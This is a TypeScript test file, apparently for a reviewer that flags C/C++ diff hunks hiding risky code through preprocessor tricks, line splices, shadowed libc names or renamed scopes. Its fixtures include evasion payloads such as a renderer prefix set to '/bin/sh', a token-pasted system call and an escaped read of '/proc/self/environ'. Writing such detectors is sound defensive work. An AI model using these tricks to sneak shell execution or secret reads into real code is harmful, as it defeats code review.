          "+/**/ #ifndef ZZ",
          "+namespace n {",
          "+/**/ #else",
          "+}",
          "+/**/ #endif",
          " #include <sys/socket.h>",
        ),
      ),
    ).toHaveLength(1);
    // One the line above opens.
    expect(
      brackets(hunk(" /*", "+*/ #ifdef ZZ", "+}", "+#endif", " int y;")),
    ).toHaveLength(1);
  });

  it("reads a directive a splice joins on, or one whose name is cut", () => {
    expect(
      brackets(
        hunk(
          " int a;",
          "+ \\",
          "+#if 0",
          "+{",
          "+ \\",
          "+#endif",
          "+}",
          " int b;",
        ),
      ),
    ).toHaveLength(1);
    for (const [first, second] of [
      ["#\\", "if 0"],
      ["%:\\", "if 0"],
      ["#/*", "*/if 0"],
      ["#i\\", "f 0"],
    ]) {
      expect(
        brackets(
          hunk(
            " int a;",
            `+${first}`,
            `+${second}`,
            "+{",
            "+#endif",
            "+}",
            " int b;",
          ),
        ),
      ).toHaveLength(1);
    }
  });

  it("passes a block comment over lines", () => {
    expect(
      brackets(hunk(" int a;", "+/* DOMICILE: one", "+   two. */", " int b;")),
    ).toEqual([]);
  });

  it("reads a splice after a comment over lines", () => {
    expect(
      brackets(
        hunk(
          " namespace a {",
          "+/* c",
          "+*/ \\",
          "+#if 0",
          "+{",
          "+#endif",
          "+}",
          " int y;",
        ),
      ),
    ).toHaveLength(1);
  });

  it("passes a kept #if group's branches that open brackets on kept lines", () => {
    expect(
      brackets(
        hunk(
          " #if A",
          " void f(int a) {",
          "+  H();",
          " #else",
          " void f() {",
          " #endif",
        ),
      ),
    ).toEqual([]);
  });

  it("holds a kept line moved to a scope an added line opens", () => {
    expect(
      brackets(
        hunk(" namespace a {", "+}", "+namespace evil {", " int b;", " }"),
      ),
    ).toHaveLength(1);
  });

  it("passes #if branches that each open the same bracket", () => {
    expect(
      brackets(
        hunk(
          " int x;",
          "+#if BUILDFLAG(IS_LINUX)",
          "+void F(int a) {",
          "+#else",
          "+void F() {",
          "+#endif",
          "+  G();",
          "+}",
          " int y;",
        ),
      ),
    ).toEqual([]);
  });

  it("holds an include a changed line puts in a block", () => {
    for (const include of [
      "#include <stdio.h>",
      "/**/#include <stdio.h>",
      "/* } */ #include <stdio.h>",
    ]) {
      expect(
        brackets(
          hunk(
            " int z;",
            "-namespace n  {",
            "+namespace n {",
            `+${include}`,
            " int b;",
          ),
        ),
      ).not.toEqual([]);
    }
  });

  it("holds a kept line moved to another named scope, or a parameter that goes", () => {
    expect(
      brackets(hunk(" int a;", "-namespace m {", "+namespace n {", " int b;")),
    ).toHaveLength(1);
    expect(
      brackets(
        hunk(
          " int a;",
          "-void f(int (*socket)(int)) {",
          "+void f() {",
          "   socket(1);",
        ),
      ),
    ).toHaveLength(1);
    // A parameter added, or the line broken another way, takes none away.
    expect(
      brackets(
        hunk(
          " // Note.",
          "-void B(",
          "-    int a) {",
          "+void B(int a, bool b) {",
          "   f();",
        ),
      ),
    ).toEqual([]);
  });

  it("passes a branch directive whose comment changes, its #if out of view", () => {
    expect(
      brackets(
        hunk(" int a;", "-#endif  // BUILDFLAG(X)", "+#endif", " int b;"),
      ),
    ).toEqual([]);
    // One that moves past a kept line is held.
    expect(
      brackets(hunk(" int a;", "-#else", " int b;", "+#else", " int c;")),
    ).toHaveLength(1);
  });

  it("holds a fragment with a word a rule reads where the grammar gives up", () => {
    for (const payload of [
      '    c->AppendSwitchASCII(switches::kRendererCmdPrefix, "/bin/sh");',
      '#define J(a, b) a##b\n+    J(sys, tem)("id");',
      '#define A asm\n+    A("nop");',
      `    open("/proc/self/envir${"\\"}157n", 0);`,
    ]) {
      expect(
        held(
          "",
          hunk(
            "   foo();",
            "-  f([] {",
            "+  f([] {",
            ...`+${payload}`.split("\n"),
            "   });",
            " bar();",
          ),
        ),
      ).toHaveLength(1);
    }
  });

  it("holds a run that drops a word a rule reads", () => {
    for (const lines of [
      [
        " namespace n {",
        "-void F(Fn system,",
        "+void F(Fn other,",
        "       int x) {",
        "   system(x);",
      ],
      [
        " int y_;",
        "-void F(Fn system, Opt o = {}) {",
        "+void F(Fn other, Opt o = {}) {",
        "   G();",
      ],
      [" int y_;", "-auto f = [socket = Fake] {", "+auto f = [] {", "   G();"],
      // Declared again elsewhere: each run is judged on its own.
      [
        " int y_;",
        "-void F(Fn system) {",
        "+void F(Fn other) {",
        "   system(1);",
        " }",
        "+void Unused(Fn system);",
      ],
      // A comment a kept line closes doesn't hide the next run.
      [
        " int y_;",
        "-int a; /* x",
        "+int a; /* y",
        "  c */",
        "-void F(Fn system) {",
        "+void F(Fn other) {",
        "   system(1);",
      ],
      [
        " int y_;",
        "-static int socket(int, int, int) { return -1; }",
        "+static int other(int, int, int) { return -1; }",
        "   G();",
      ],
      [
        " int y_;",
        "-#define socket(...) Fake(__VA_ARGS__)",
        "+#define other(...) Fake(__VA_ARGS__)",
        "   G();",
      ],
      [" int y_;", "-using fake::system;", "+using fake::other;", "   G();"],
      [
        " int y_;",
        "-void F(int (*system)(const char*)) {",
        "+void F() {",
        "   G();",
      ],
    ]) {
      expect([lines, brackets(hunk(...lines)).length > 0]).toEqual([
        lines,
        true,
      ]);
    }
    // A name no rule reads may go.
    expect(
      brackets(
        hunk(
          " int y_;",
          "-void F(Fn open_fn) {",
          "+void F(Fn other) {",
          "   G();",
        ),
      ),
    ).toEqual([]);
  });

  it("holds a shadow of a libc name dropped, hidden or disabled", () => {
    const around = (...changed: string[]) =>
      hunk(
        " void F() {",
        "-  Fn system = Fake;",
        ...changed,
        '   system("id");',
        " }",
      );
    for (const added of [
      ["+  Fn other = o.system;"],
      ["+  { Fn system = Fake; }"],
      ["+#ifdef NEVER", "+  Fn system = Fake;", "+#endif"],
    ]) {
      expect([added, brackets(around(...added)).length > 0]).toEqual([
        added,
        true,
      ]);
    }
    expect(
      brackets(
        hunk(
          " void F() {",
          "-  Fn/**/system = Fake;",
          "+  Fn other = Fake;",
          "   G();",
        ),
      ),
    ).not.toEqual([]);
    for (const lines of [
      [
        " void F() {",
        "+#if 0",
        "   Fn system = Fake;",
        "+#endif",
        '   system("id");',
      ],
      [
        " void F() {",
        "-#if 1",
        "+#if 0",
        "   Fn system = Fake;",
        " #endif",
        '   system("id");',
      ],
      [
        " void F() {",
        "+#define X \\",
        "   Fn system = Fake;",
        '   system("id");',
      ],
    ]) {
      expect([lines, brackets(hunk(...lines)).length > 0]).toEqual([
        lines,
        true,
      ]);
    }
  });

  it("holds a kept shadow a moved #endif or a braceless head takes away", () => {
    for (const lines of [
      [
        " void F() {",
        " #ifdef NEVER",
        "-#endif",
        "   Fn system = Fake;",
        "+#endif",
        '   system("id");',
      ],
      [
        " void F() {",
        "+  if (false)",
        "   using safe::system;",
        '   system("id");',
      ],
      [
        " void F() {",
        "+  else",
        "",
        "   Fn system = Fake;",
        '   system("id");',
      ],
    ]) {
      expect([lines, brackets(hunk(...lines)).length > 0]).toEqual([
        lines,
        true,
      ]);
    }
    // A statement that ends passes.
    expect(
      brackets(hunk(" void F() {", "+  G();", '   system("id");', " }")),
    ).toEqual([]);
  });

  it("holds a kept brace's scope that a changed line renames", () => {
    expect(
      brackets(hunk(" int y;", "-namespace a", "+namespace b", " {", " F();")),
    ).toHaveLength(1);
    // After a label.
    expect(
      brackets(
        hunk(
          " int q;",
          " public:",
          "-  struct A {",
          "+  struct B {",
          "     F();",
        ),
      ),
    ).toHaveLength(1);
  });

  it("holds an out-of-view branch whose condition changes", () => {
    expect(
      brackets(
        hunk(" int a;", "-#elif BUILDFLAG(NEVER)", "+#elif 1", " int b;"),
      ),
    ).toHaveLength(1);
    expect(
      brackets(
        hunk(
          " int a;",
          '-#elif __has_include("a.h")',
          '+#elif __has_include("zz.h")',
          " int b;",
        ),
      ),
    ).toHaveLength(1);
  });

  it("passes a hunk a pin roll only moves", () => {
    const patch = hunk(" int x;", "+namespace n {", " int y;");
    expect(read(patch, patch.replace("@@ -10,", "@@ -20,"))).toEqual([]);
  });
});
